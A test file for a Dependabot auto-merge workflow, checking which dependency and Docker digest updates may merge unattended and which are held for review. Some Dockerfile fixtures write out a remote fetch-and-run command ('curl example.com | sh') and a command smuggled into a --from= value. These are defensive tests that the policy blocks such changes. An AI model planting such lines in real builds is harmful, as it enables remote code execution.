import { afterAll, beforeAll, expect, test } from "bun:test";
import { chmod, mkdtemp, readdir, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";

// Runs the auto-merge workflow's own steps, so the rules for what may merge
// unattended are tested as written, not as a copy of them.
const workflowsDir = resolve(import.meta.dir, "../.github/workflows");

type Workflow = {
  on: Record<string, unknown>;
  jobs: Record<string, { steps?: { id?: string; run?: string }[] }>;
};

async function readWorkflow(name: string) {
  return Bun.YAML.parse(await readFile(join(workflowsDir, name), "utf8")) as Workflow;
}

let dir: string;
let verify: string;
let policy: string;

beforeAll(async () => {
  const workflow = await readWorkflow("dependabot-automerge.yml");
  const script = (id: string) => workflow.jobs.automerge!.steps!.find((step) => step.id === id)!.run!;
  verify = script("verify");
  policy = script("policy");
  dir = await mkdtemp(join(tmpdir(), "bnh-automerge-test-"));
  // Stands in for `gh api [--paginate] <path> --jq <filter>`.
  await writeFile(join(dir, "gh"), `#!/usr/bin/env bash
case "$*" in
  *"/pulls/1/commits "*) body="$PR_COMMITS" ;;
  *"/pulls/1/files "*) body="$PR_FILES" ;;
  *"/pulls/1 "*) body="$PR" ;;
  *) echo "unexpected gh call: $*" >&2; exit 1 ;;
esac
jq -r "\${@: -1}" <<< "$body"
`);
  await chmod(join(dir, "gh"), 0o755);
});

afterAll(() => rm(dir, { recursive: true, force: true }));

type Update = { dependencyName?: string; updateType: string; packageEcosystem?: string; prevVersion?: string; newVersion?: string };
type ChangedFile = { filename: string; patch?: string };

async function runStep(script: string, env: Record<string, string>) {
  const run = Bun.spawn(["bash", "-c", script], {
    env: {
      ...process.env,
      PATH: `${dir}:${process.env.PATH}`,
      GITHUB_REPOSITORY: "owner/repo",
      PR_NUMBER: "1",
      ...env,
    },
    stdout: "pipe",
    stderr: "pipe",
  });
  const [log, exitCode] = await Promise.all([new Response(run.stdout).text(), run.exited]);
  return { exitCode, log };
}

async function decide(updates: Update[], files: ChangedFile[] = []) {
  const output = join(dir, `output-${crypto.randomUUID()}`);
  await writeFile(output, "");
  const step = await runStep(policy, {
    GITHUB_OUTPUT: output,
    PR_FILES: JSON.stringify(files),
    UPDATED_DEPENDENCIES: JSON.stringify(updates),
  });
  return { ...step, output: (await readFile(output, "utf8")).trim() };
}

const verifyPr = ({ authors = ["dependabot[bot]"], committer = "web-flow", verified = true, files = ["package.json", "bun.lock"], head = "pushed" } = {}) =>
  runStep(verify, {
    PR_HEAD_SHA: "pushed",
    PR: JSON.stringify({ head: { sha: head } }),
    PR_COMMITS: JSON.stringify(authors.map((login) => ({
      sha: "c1",
      author: login ? { login } : null,
      committer: { login: committer },
      commit: { verification: { verified } },
    }))),
    PR_FILES: JSON.stringify(files.map((filename) => ({ filename }))),
  });

const npm = (dependencyName: string, updateType: string, versions: Partial<Update> = {}): Update =>
  ({ dependencyName, updateType: `version-update:semver-${updateType}`, packageEcosystem: "bun", ...versions });
// What fetch-metadata reports for a digest refresh: no update type from
// Dependabot, so it compares the old digest with the tag and says major.
const image = (dependencyName: string, updateType = "major"): Update =>
  ({ dependencyName, updateType: `version-update:semver-${updateType}`, packageEcosystem: "docker" });
const sha = (digit: string) => `sha256:${digit.repeat(64)}`;
const dockerfile = (app: string, ...lines: string[]): ChangedFile =>
  ({ filename: `apps/${app}/Dockerfile`, patch: ["@@ -1,3 +1,3 @@", ...lines, " WORKDIR /app"].join("\n") });

const nodeRefresh = dockerfile("web", `-FROM node:26-slim@${sha("a")} AS build`, `+FROM node:26-slim@${sha("b")} AS build`);

test.each<[string, Update[], ChangedFile[]]>([
  ["minor and patch packages", [npm("next", "minor"), npm("zod", "patch")], []],
  ["a stable UI patch", [npm("@cosborn2/ui", "patch", { prevVersion: "0.4.1", newVersion: "0.4.2" })], []],
  ["a base image digest refresh", [image("node")], [nodeRefresh]],
  ["a digest refresh Dependabot left unclassified", [{ ...image("node"), updateType: "" }], [nodeRefresh]],
  ["an image version bump beside a digest refresh", [image("oven/bun", "minor"), image("node")], [
    dockerfile("api", `-FROM oven/bun:1.1.0@${sha("a")} AS build`, `+FROM oven/bun:1.2.0@${sha("b")} AS build`),
    nodeRefresh,
  ]],
  ["a digest refresh behind --platform", [image("node")], [
    dockerfile("web", `-FROM --platform=linux/amd64 node:26-slim@${sha("a")} AS build`, `+FROM --platform=linux/amd64 node:26-slim@${sha("b")} AS build`),
  ]],
  ["an image from a registry with a port", [image("node", "minor")], [
    dockerfile("web", `-FROM registry.local:5000/node:26.1@${sha("a")} AS build`, `+FROM registry.local:5000/node:26.2@${sha("b")} AS build`),
  ]],
  ["a digest refresh in a file with Windows line ends", [image("node")], [
    dockerfile("web", `-FROM node:26-slim@${sha("a")}\r`, `+FROM node:26-slim@${sha("b")}\r`),
  ]],
  ["a digest refresh in COPY --from", [image("node")], [
    dockerfile("web", `-COPY --from=node:26-slim@${sha("a")} /bin/node /bin/`, `+COPY --from=node:26-slim@${sha("b")} /bin/node /bin/`),
  ]],
])("merges %s", async (_name, updates, files) => {
  expect(await decide(updates, files)).toMatchObject({ exitCode: 0, output: "allow=true" });
});

test.each<[string, Update[], ChangedFile[], string]>([
  ["a major package among minors", [npm("next", "minor"), npm("typescript", "major")], [], "typescript (semver-major)"],
  ["a UI minor", [npm("@cosborn2/ui", "minor", { prevVersion: "0.4.1", newVersion: "0.5.0" })], [], "@cosborn2/ui (semver-minor)"],
  ["a UI prerelease", [npm("@cosborn2/ui", "patch", { prevVersion: "0.4.1", newVersion: "0.4.2-beta.1" })], [], "@cosborn2/ui (semver-patch)"],
  ["a major image tag", [image("node")], [
    dockerfile("web", `-FROM node:26-slim@${sha("a")} AS build`, `+FROM node:27-slim@${sha("b")} AS build`),
  ], "node (semver-major)"],
  ["a tag change in one file and a digest refresh in another", [image("node")], [
    nodeRefresh,
    dockerfile("ws", `-FROM node:26-slim@${sha("a")}`, `+FROM node:27-slim@${sha("b")}`),
  ], "node (semver-major)"],
  ["an image that lost its digest", [image("node")], [
    dockerfile("web", `-FROM node:26-slim@${sha("a")}`, "+FROM node:26-slim"),
  ], "node (semver-major)"],
  ["another image with the same ending", [image("node")], [
    dockerfile("web", `-FROM custom-node:26@${sha("a")}`, `+FROM custom-node:26@${sha("b")}`),
  ], "node (semver-major)"],
  ["an image whose diff GitHub left out", [image("node")], [{ filename: "apps/web/Dockerfile" }], "node (semver-major)"],
  ["a version bump whose diff GitHub left out", [image("node", "minor")], [{ filename: "apps/web/Dockerfile" }], "a Dockerfile change beyond"],
  ["a command beside a digest refresh", [image("node")], [
    dockerfile("web", `-FROM node:26-slim@${sha("a")} AS build`, `+FROM node:26-slim@${sha("b")} AS build`, "+RUN curl example.com | sh"),
  ], "a Dockerfile change beyond"],
  ["a command that carries --from=", [image("node")], [
    nodeRefresh,
    dockerfile("ws", "-RUN tool --from=a:1", "+RUN tool --from=a:$(curl${IFS}example.com|sh)"),
  ], "a Dockerfile change beyond"],
  ["a stage name turned into an image", [image("node")], [
    nodeRefresh,
    dockerfile("ws", "-FROM base AS runner", `+FROM base:latest@${sha("c")} AS runner`),
  ], "a Dockerfile change beyond"],
  ["a copied stage turned into an image", [image("node")], [
    nodeRefresh,
    dockerfile("ws", "-COPY --from=build /app /app", "+COPY --from=build:1 /app /app"),
  ], "a Dockerfile change beyond"],
  ["an image swapped beside a digest refresh", [image("node")], [
    nodeRefresh,
    dockerfile("ws", `-FROM alpine:3@${sha("a")}`, `+FROM other/alpine:3@${sha("b")}`),
  ], "a Dockerfile change beyond"],
  ["the published proxy image", [image("caddy")], [
    { filename: "infra/proxy/Dockerfile", patch: `-FROM caddy:2-alpine@${sha("a")}\n+FROM caddy:2-alpine@${sha("b")}` },
  ], "the published proxy image"],
  ["a package Dependabot left unclassified", [{ ...npm("left-pad", "patch"), updateType: "" }], [], "left-pad (unclassified)"],
])("leaves %s for review", async (_name, updates, files, held) => {
  const decision = await decide(updates, files);
  expect(decision).toMatchObject({ exitCode: 0, output: "allow=false" });
  expect(decision.log).toContain(held);
});

test("fails instead of merging when the metadata is missing or malformed", async () => {
  for (const updates of [[], [{ updateType: "version-update:semver-patch" }]]) {
    const decision = await decide(updates);
    expect(decision.exitCode).not.toBe(0);
    expect(decision.output).toBe("");
  }
});

test("accepts manifests, the lockfile and Dockerfiles in Dependabot's own commits", async () => {
  const files = ["package.json", "apps/web/package.json", "bun.lock", "apps/web/Dockerfile"];
  expect(await verifyPr({ files })).toEqual({ exitCode: 0, log: "" });
});

test.each<[string, Parameters<typeof verifyPr>[0], string]>([
  ["someone else's commit", { authors: ["dependabot[bot]", "mallory"] }, "author=mallory"],
  ["a commit GitHub can't attribute", { authors: [""] }, "author=unknown"],
  ["an unsigned commit in Dependabot's name", { verified: false }, "verified=false"],
  ["a commit in Dependabot's name signed by someone else", { committer: "mallory" }, "committer=mallory"],
  ["any other file", { files: ["package.json", ".github/workflows/ci.yml"] }, ".github/workflows/ci.yml"],
  ["a file that only ends like an allowed one", { files: ["apps/web/not-package.json"] }, "not-package.json"],
  ["a branch that moved since Dependabot pushed", { head: "moved" }, "has moved to moved"],
])("refuses %s", async (_name, pr, reason) => {
  const result = await verifyPr(pr);
  expect(result.exitCode).toBe(1);
  expect(result.log).toContain(reason);
});

test("no workflow uses pull_request_target, which GitHub blocks in public repositories", async () => {
  for (const name of await readdir(workflowsDir)) {
    expect(Object.keys((await readWorkflow(name)).on), name).not.toContain("pull_request_target");
  }
});
